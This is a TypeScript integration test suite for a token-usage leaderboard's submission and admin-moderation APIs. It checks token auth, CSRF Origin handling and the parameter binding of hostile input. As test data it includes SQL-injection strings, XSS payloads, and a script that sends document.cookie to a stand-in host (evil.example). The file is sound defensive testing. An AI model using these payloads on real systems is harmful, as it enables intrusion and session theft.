import { createHash, randomInt, randomUUID } from "node:crypto";
import type { Sql } from "postgres";
import { afterAll, afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import type { SubmissionData } from "@/lib/validation/submission";

const state = vi.hoisted(() => ({ client: undefined as Sql | undefined, cookie: undefined as string | undefined }));

vi.mock("@/lib/db", async () => {
  const { default: postgres } = await import("postgres");
  const { drizzle } = await import("drizzle-orm/postgres-js");
  const schema = await import("@/lib/db/schema");
  const client = postgres(process.env.DATABASE_URL ?? "postgres://unused", { max: 5, prepare: false });
  state.client = client;
  return { ...schema, db: drizzle(client, { schema }) };
});
vi.mock("next/cache", () => ({
  revalidateTag: vi.fn(), revalidatePath: vi.fn(), unstable_cache: <T>(fn: T) => fn,
}));
vi.mock("next/headers", () => ({
  cookies: async () => ({ get: (name: string) => name === "tt_session" && state.cookie ? { value: state.cookie } : undefined }),
}));
vi.mock("@/lib/groups/cache", () => ({ revalidateUserGroupLeaderboards: vi.fn() }));
vi.mock("@/lib/leaderboard/getLeaderboard", () => ({ getLeaderboardData: vi.fn(async () => ({})) }));

import { POST } from "@/app/api/submit/route";
import { GET as getModerationUser, POST as moderate } from "@/app/api/admin/moderation/[username]/route";
import { GET as getCandidates } from "@/app/api/admin/moderation/candidates/route";
import { applyModerationAction, findModerationTarget, getModerationHistory } from "@/lib/moderation/actions";
import { getModerationCandidates } from "@/lib/moderation/candidates";
import { evaluateSubmissionForWithholding, getWithholdingUsageTotals, hasPerInferenceMessageCount } from "@/lib/moderation/withholding";
import { validateSubmission } from "@/lib/validation/submission";

const describeWithPostgres = process.env.SUBMISSION_WITHHOLDING_DB_INTEGRATION === "1" ? describe : describe.skip;
const fixtureIds: string[] = [];
const unauthorizedRequests: Array<{ name: string; token?: string; headers: Record<string, string> }> = [
  { name: "missing token", headers: {} },
  { name: "session cookie without a personal token", headers: { cookie: "tt_session=forged" } },
  { name: "invalid token", token: "tt_invalid", headers: {} },
  { name: "SQL injection in token", token: "tt_' OR 1=1; --", headers: {} },
  { name: "unsupported authorization scheme", headers: { authorization: "Basic tt_forged" } },
];

function database(): Sql {
  if (!state.client) throw new Error("Test database was not initialized");
  return state.client;
}

async function account(expiresAt: Date | null = null) {
  const id = randomUUID();
  const tokenId = randomUUID();
  const token = `tt_${randomUUID().replaceAll("-", "")}`;
  const username = `security${id.replaceAll("-", "").slice(0, 12)}`;
  const githubId = randomInt(1_000_000_000, 2_000_000_000);
  const sql = database();
  fixtureIds.push(id);
  await sql`INSERT INTO users (id, github_id, username) VALUES (${id}, ${githubId}, ${username})`;
  await sql`INSERT INTO api_tokens (id, user_id, token, name, expires_at) VALUES (${tokenId}, ${id}, ${createHash("sha256").update(token).digest("hex")}, 'test', ${expiresAt?.toISOString() ?? null})`;
  return { id, tokenId, token, username, githubId };
}

async function webSession(a: { id: string }, expiresAt = new Date(Date.now() + 60_000)) {
  const token = randomUUID();
  await database()`INSERT INTO sessions (user_id, token_hash, expires_at) VALUES (${a.id}, ${createHash("sha256").update(token).digest("hex")}, ${expiresAt.toISOString()})`;
  return token;
}

function moderateRequest(username: string, origin = "http://localhost") {
  return moderate(new Request(`http://localhost/api/admin/moderation/${username}`, {
    method: "POST", headers: { origin, "content-type": "application/json" },
    body: JSON.stringify({ action: "hide", reason: "Under investigation" }),
  }), { params: Promise.resolve({ username }) });
}

function payload(modelId = "gpt-5", input = 1000): SubmissionData {
  const tokens = { input, output: 100, cacheRead: 0, cacheWrite: 0, reasoning: 0 };
  const totalTokens = input + 100;
  return {
    meta: { generatedAt: "2026-05-01T00:00:00Z", version: "4.20.0", dateRange: { start: "2026-04-30", end: "2026-04-30" } },
    device: { id: "security-device" },
    summary: { totalTokens, totalCost: 1, totalDays: 1, activeDays: 1, averagePerDay: 1, maxCostInSingleDay: 1, clients: ["opencode"], models: [modelId] },
    years: [{ year: "2026", totalTokens, totalCost: 1, range: { start: "2026-04-30", end: "2026-04-30" } }],
    contributions: [{ date: "2026-04-30", clients: [{ client: "opencode", modelId, tokens, cost: 1, messages: 1 }], totals: { tokens: totalTokens, cost: 1, messages: 1 }, intensity: 1, tokenBreakdown: tokens }],
  };
}

function submit(token?: string, data: unknown = payload(), headers: Record<string, string> = {}) {
  const rawCookie = headers.cookie ?? headers.Cookie;
  if (rawCookie !== undefined) {
    const match = /(?:^|;\s*)tt_session=([^;]+)/.exec(rawCookie);
    state.cookie = match?.[1];
  }
  return POST(new Request("http://localhost/api/submit", {
    method: "POST",
    headers: { "content-type": "application/json", ...(token ? { authorization: `Bearer ${token}` } : {}), ...headers },
    body: JSON.stringify(data),
  }));
}

async function expectNoSubmission(a: Awaited<ReturnType<typeof account>>) {
  const sql = database();
  expect(await sql`SELECT id FROM submissions WHERE user_id = ${a.id}`).toHaveLength(0);
  expect(await sql`SELECT id FROM submitted_devices WHERE user_id = ${a.id}`).toHaveLength(0);
  expect(await sql`SELECT id FROM moderation_actions WHERE target_user_id = ${a.id}`).toHaveLength(0);
  const [row] = await sql`SELECT last_used_at FROM api_tokens WHERE id = ${a.tokenId}`;
  if (row) expect(row.last_used_at).toBeNull();
}

// Real token hashing, validation, route logic and PostgreSQL queries; only
// Next.js cache side effects are replaced. Run against a migrated test DB.
describeWithPostgres("submission security PostgreSQL integration", () => {
  beforeEach(() => {
    state.cookie = undefined;
    vi.stubEnv("TOKSCALE_ADMIN_GITHUB_IDS", "");
    vi.stubEnv("APP_URL", "http://localhost");
    vi.stubEnv("CSRF_ALLOWED_ORIGINS", "http://localhost");
    vi.spyOn(console, "warn").mockImplementation(() => {});
  });
  afterEach(() => {
    vi.restoreAllMocks();
    vi.unstubAllEnvs();
  });
  afterAll(async () => {
    const sql = database();
    for (const id of fixtureIds) await sql`DELETE FROM users WHERE id = ${id}`;
    await sql.end();
  });

  it.each(unauthorizedRequests)("rejects $name without writing usage", async ({ token, headers }) => {
    const a = await account();
    const response = await submit(token, payload(), headers);
    expect(response.status).toBe(401);
    await expectNoSubmission(a);
  });

  it("rejects an active web session cookie or session token without a personal API token", async () => {
    const a = await account();
    const sessionToken = await webSession(a);
    const cookieResponse = await submit(undefined, payload(), { cookie: `tt_session=${sessionToken}` });
    expect(cookieResponse.status).toBe(401);
    expect(state.cookie).toBe(sessionToken);

    const bearerSessionResponse = await submit(sessionToken, payload(), { cookie: `tt_session=${sessionToken}` });
    expect(bearerSessionResponse.status).toBe(401);
    await expectNoSubmission(a);
  });

  it("rejects expired tokens before any submission write", async () => {
    const a = await account(new Date(Date.now() - 60_000));
    const response = await submit(a.token);
    expect(response.status).toBe(401);
    expect(await response.json()).toEqual({ error: "API token has expired" });
    await expectNoSubmission(a);
  });

  it("rejects a revoked token even when the former owner still exists", async () => {
    const a = await account();
    await database()`DELETE FROM api_tokens WHERE id = ${a.tokenId}`;
    expect((await submit(a.token)).status).toBe(401);
    await expectNoSubmission(a);
  });

  it("uses the authenticated owner despite forged user, device and moderation fields", async () => {
    const owner = await account();
    const victim = await account();
    const response = await submit(owner.token, {
      ...payload(), userId: victim.id, username: victim.username,
      device: { id: "security-device", userId: victim.id },
      leaderboardHidden: true, actorUsername: "system", action: "hide",
    });
    expect(response.status).toBe(200);
    expect((await response.json()).username).toBe(owner.username);
    const sql = database();
    expect(await sql`SELECT id FROM submissions WHERE user_id = ${owner.id}`).toHaveLength(1);
    expect(await sql`SELECT id FROM submitted_devices WHERE user_id = ${owner.id}`).toHaveLength(1);
    await expectNoSubmission(victim);
  });

  it("accepts legacy usage without storing MCP names and clears old names on resubmit", async () => {
    const a = await account();
    const sql = database();
    const legacy = { ...payload(), mcpServers: ["private-tool"] };
    expect(validateSubmission(legacy).data).toEqual(payload());

    const submitAndCheck = async () => {
      const response = await submit(a.token, legacy);
      expect(response.status).toBe(200);
      expect(await response.text()).not.toContain("private-tool");
      const [row] = await sql`SELECT mcp_servers, total_tokens FROM submissions WHERE user_id = ${a.id}`;
      expect(row.mcp_servers).toBeNull();
      expect(Number(row.total_tokens)).toBe(legacy.summary.totalTokens);
    };

    await submitAndCheck();
    await sql`UPDATE submissions SET mcp_servers = '["old-tool"]'::jsonb WHERE user_id = ${a.id}`;
    await submitAndCheck();
  });

  it("stores SQL and HTML model names literally without executing them", async () => {
    const a = await account();
    const model = "fake-'); UPDATE users SET leaderboard_hidden = true; DROP TABLE moderation_actions; -- <img src=x onerror=alert(1)>";
    const data = payload(model);
    expect(validateSubmission(data).valid).toBe(true);
    expect((await submit(a.token, data)).status).toBe(200);
    const sql = database();
    const [row] = await sql`SELECT d.source_breakdown, u.leaderboard_hidden FROM daily_breakdown d JOIN submissions s ON s.id = d.submission_id JOIN users u ON u.id = s.user_id WHERE u.id = ${a.id}`;
    expect(row.source_breakdown.opencode.models[model].tokens).toBe(1100);
    expect(row.leaderboard_hidden).toBe(false);
    expect(await getModerationHistory(a.id)).toEqual([]);
    const candidate = (await getModerationCandidates()).find(c => c.userId === a.id);
    expect(candidate?.slopModels).toContain(model);
  });

  it("binds hostile moderation usernames and reasons as values", async () => {
    const target = await account();
    const admin = await account();
    const sql = database();
    const injection = "' OR 1=1; DROP TABLE users; --";
    expect(await findModerationTarget(injection)).toBeNull();
    expect(await findModerationTarget(target.username.toUpperCase())).toMatchObject({ id: target.id });
    const reason = `${injection} <svg onload=alert(1)>`;
    await applyModerationAction({
      target: { id: target.id, username: target.username, leaderboardHidden: false },
      actorUserId: admin.id, actorUsername: admin.username, action: "hide", reason,
    });
    expect((await getModerationHistory(target.id))[0].reason).toBe(reason);
    const [actor] = await sql`SELECT leaderboard_hidden FROM users WHERE id = ${admin.id}`;
    expect(actor.leaderboard_hidden).toBe(false);
  });

  it("cannot forge an administrator restore through submission data", async () => {
    const a = await account();
    expect((await submit(a.token, payload("gpt-5", 200_000_000))).status).toBe(200);
    expect(await getModerationHistory(a.id)).toHaveLength(1);
    expect((await submit(a.token, {
      ...payload(), leaderboardHidden: false, action: "unhide", actorUsername: "admin",
      moderationActions: [{ targetUserId: a.id, action: "unhide", actorUsername: "admin" }],
    })).status).toBe(200);
    const [row] = await database()`SELECT leaderboard_hidden FROM users WHERE id = ${a.id}`;
    expect(row.leaderboard_hidden).toBe(true);
    const history = await getModerationHistory(a.id);
    expect(history).toHaveLength(1);
    expect(history[0]).toMatchObject({ action: "hide", actorUsername: "system" });
  });

  it("rejects expired and fabricated web-session cookies against the real session ledger", async () => {
    const admin = await account();
    const target = await account();
    vi.stubEnv("TOKSCALE_ADMIN_GITHUB_IDS", String(admin.githubId));
    const expired = await webSession(admin, new Date(Date.now() - 60_000));
    for (const cookie of [expired, "' OR 1=1; --", randomUUID()]) {
      state.cookie = cookie;
      expect((await moderateRequest(target.username)).status).toBe(404);
      expect((await getCandidates(new Request("http://localhost/api/admin/moderation/candidates"))).status).toBe(404);
    }
    expect(await getModerationHistory(target.id)).toEqual([]);
  });

  it("does not grant admin authority to a real personal token or ordinary web session", async () => {
    const admin = await account();
    const ordinary = await account();
    const target = await account();
    vi.stubEnv("TOKSCALE_ADMIN_GITHUB_IDS", String(admin.githubId));
    const request = new Request("http://localhost/api/admin/moderation/candidates", { headers: { authorization: `Bearer ${admin.token}` } });
    expect((await getCandidates(request)).status).toBe(404);
    state.cookie = await webSession(ordinary);
    expect((await moderateRequest(target.username)).status).toBe(404);
    expect(await getModerationHistory(target.id)).toEqual([]);
  });

  it("requires a valid admin session and matching Origin before writing a real moderation action", async () => {
    const admin = await account();
    const target = await account();
    vi.stubEnv("TOKSCALE_ADMIN_GITHUB_IDS", String(admin.githubId));
    state.cookie = await webSession(admin);
    expect((await moderateRequest(target.username, "https://attacker.example")).status).toBe(404);
    expect(await getModerationHistory(target.id)).toEqual([]);
    expect((await moderateRequest(target.username)).status).toBe(200);
    const history = await getModerationHistory(target.id);
    expect(history).toHaveLength(1);
    expect(history[0]).toMatchObject({ action: "hide", actorUsername: admin.username });
  });

  it("rejects missing, null, prefix-spoofed, and port-mismatched Origin headers on mutating admin requests", async () => {
    const admin = await account();
    const target = await account();
    vi.stubEnv("TOKSCALE_ADMIN_GITHUB_IDS", String(admin.githubId));
    state.cookie = await webSession(admin);

    const missingOriginReq = new Request(`http://localhost/api/admin/moderation/${target.username}`, {
      method: "POST",
      headers: { "content-type": "application/json", referer: "http://localhost/admin/moderation" },
      body: JSON.stringify({ action: "hide", reason: "Under investigation" }),
    });
    expect((await moderate(missingOriginReq, { params: Promise.resolve({ username: target.username }) })).status).toBe(404);

    for (const badOrigin of [
      "null",
      "http://localhost.attacker.example",
      "http://attacker.example/http://localhost",
      "http://localhost:9999",
      "https://localhost",
    ]) {
      expect((await moderateRequest(target.username, badOrigin)).status).toBe(404);
    }
    expect(await getModerationHistory(target.id)).toEqual([]);
  });

  it("fails closed when TOKSCALE_ADMIN_GITHUB_IDS contains malformed or non-positive entries", async () => {
    const admin = await account();
    const target = await account();
    state.cookie = await webSession(admin);

    for (const malformedAllowlist of [
      "0",
      "-1",
      `0x${admin.githubId.toString(16)}`,
      `${admin.githubId},not-a-number`,
      `${admin.githubId},0`,
      `${admin.githubId},-42`,
    ]) {
      vi.stubEnv("TOKSCALE_ADMIN_GITHUB_IDS", malformedAllowlist);
      expect((await moderateRequest(target.username)).status).toBe(404);
      expect((await getCandidates(new Request("http://localhost/api/admin/moderation/candidates"))).status).toBe(404);
    }
    expect(await getModerationHistory(target.id)).toEqual([]);
  });

  it("tolerates prototype-pollution keys, SQL payloads, and hostile JSONB shapes without SQL errors or XSS execution", async () => {
    const admin = await account();
    const a = await account();
    vi.stubEnv("TOKSCALE_ADMIN_GITHUB_IDS", String(admin.githubId));
    state.cookie = await webSession(admin);

    for (const hostileModel of [
      "__proto__",
      "constructor",
      "prototype",
      "fake-model\" onmouseover=\"alert(1)\" <script>alert(1)</script>",
      "gpt-99'; SELECT pg_sleep(5); --",
    ]) {
      const data = payload(hostileModel);
      data.device = { id: "security-device", name: "<img src=x onerror=alert(1)>'; DROP TABLE submitted_devices; --" };
      expect((await submit(a.token, data)).status).toBe(200);
    }

    // Inject hostile non-numeric and SQL-meta values directly into JSONB to verify
    // candidate CTE regex guards and jsonb_typeof checks prevent 22P02 cast crashes.
    const sql = database();
    await sql`
      UPDATE daily_breakdown
      SET source_breakdown = source_breakdown || jsonb_build_object(
        'cursor', jsonb_build_object(
          'tokens', '1; DROP TABLE users;--',
          'cost', 'Infinity',
          'modelId', 'premium-tool-call',
          'models', jsonb_build_object(
            'premium-tool-call', jsonb_build_object('tokens', 'NaN', 'cost', '1e999999', 'input', repeat('9', 131073))
          )
        ),
        'opencode', (source_breakdown->'opencode') || jsonb_build_object(
          'messages', '0; DROP TABLE moderation_actions;--'
        )
      )
      WHERE submission_id = (SELECT id FROM submissions WHERE user_id = ${a.id})
    `;

    const candidatesRes = await getCandidates(new Request("http://localhost/api/admin/moderation/candidates"));
    expect(candidatesRes.status).toBe(200);
    expect(candidatesRes.headers.get("content-type")).toContain("application/json");
    const candidatesBody = await candidatesRes.json();
    const candidate = candidatesBody.candidates.find((c: { userId: string }) => c.userId === a.id);
    expect(candidate).toBeDefined();

    const xssReason = "<script>fetch('https://evil.example?c='+document.cookie)</script>";
    const modRes = await moderate(
      new Request(`http://localhost/api/admin/moderation/${a.username}`, {
        method: "POST",
        headers: { origin: "http://localhost", "content-type": "application/json" },
        body: JSON.stringify({ action: "hide", reason: xssReason }),
      }),
      { params: Promise.resolve({ username: a.username }) }
    );
    expect(modRes.status).toBe(200);

    const historyRes = await getModerationUser(
      new Request(`http://localhost/api/admin/moderation/${a.username}`),
      { params: Promise.resolve({ username: a.username }) }
    );
    expect(historyRes.status).toBe(200);
    expect(historyRes.headers.get("content-type")).toContain("application/json");
    const historyBody = await historyRes.json();
    expect(historyBody.history[0].reason).toBe(xssReason);
  });

  it("clamps IEEE-754 Infinity overflows ('1e309') fail-closed and normalizes whitespace client keys identically in JS and SQL", async () => {
    const a = await account();
    const b = await account();
    expect((await submit(a.token, payload("gpt-4o", 1_000))).status).toBe(200);
    expect((await submit(b.token, payload("gpt-4o", 50_000_000))).status).toBe(200);

    const jsTotals = getWithholdingUsageTotals([
      {
        date: "2026-04-30",
        tokens: 1_100,
        outputTokens: 100,
        sourceBreakdown: {
          opencode: {
            tokens: "1e309",
            messages: "1",
            models: { "gpt-4o": { tokens: "1e309", messages: "1" } },
          },
          "\uFEFFclaude\t": {
            tokens: 500_000_000,
            messages: 1,
          },
        },
      },
    ]);
    expect(hasPerInferenceMessageCount("\uFEFFclaude\t")).toBe(false);
    expect(hasPerInferenceMessageCount("\uFEFFclaude")).toBe(false);
    expect(evaluateSubmissionForWithholding(jsTotals).shouldWithhold).toBe(true);

    const sql = database();
    await sql`
      UPDATE daily_breakdown
      SET source_breakdown = jsonb_build_object(
        'opencode', jsonb_build_object(
          'tokens', '1e309',
          'messages', '1',
          'models', jsonb_build_object('gpt-4o', jsonb_build_object('tokens', '1e309', 'messages', '1'))
        )
      )
      WHERE submission_id = (SELECT id FROM submissions WHERE user_id = ${a.id})
    `;
    await sql`
      UPDATE daily_breakdown
      SET source_breakdown = jsonb_build_object(
        E'\\uFEFFclaude\\t', jsonb_build_object(
          'tokens', 500000000,
          'messages', 1
        )
      )
      WHERE submission_id = (SELECT id FROM submissions WHERE user_id = ${b.id})
    `;

    const candidates = await getModerationCandidates();
    const candA = candidates.find((c) => c.userId === a.id);
    expect(candA).toBeDefined();
    expect(candA?.maxTokensPerMessage).toBeGreaterThan(100_000_000);
    expect(candA?.signals.some((s) => s.key === "usageLimit" || s.key === "tokensPerMessage")).toBe(true);

    const candB = candidates.find((c) => c.userId === b.id);
    expect(candB?.maxTokensPerMessage ?? 0).toBe(0);
  });
});
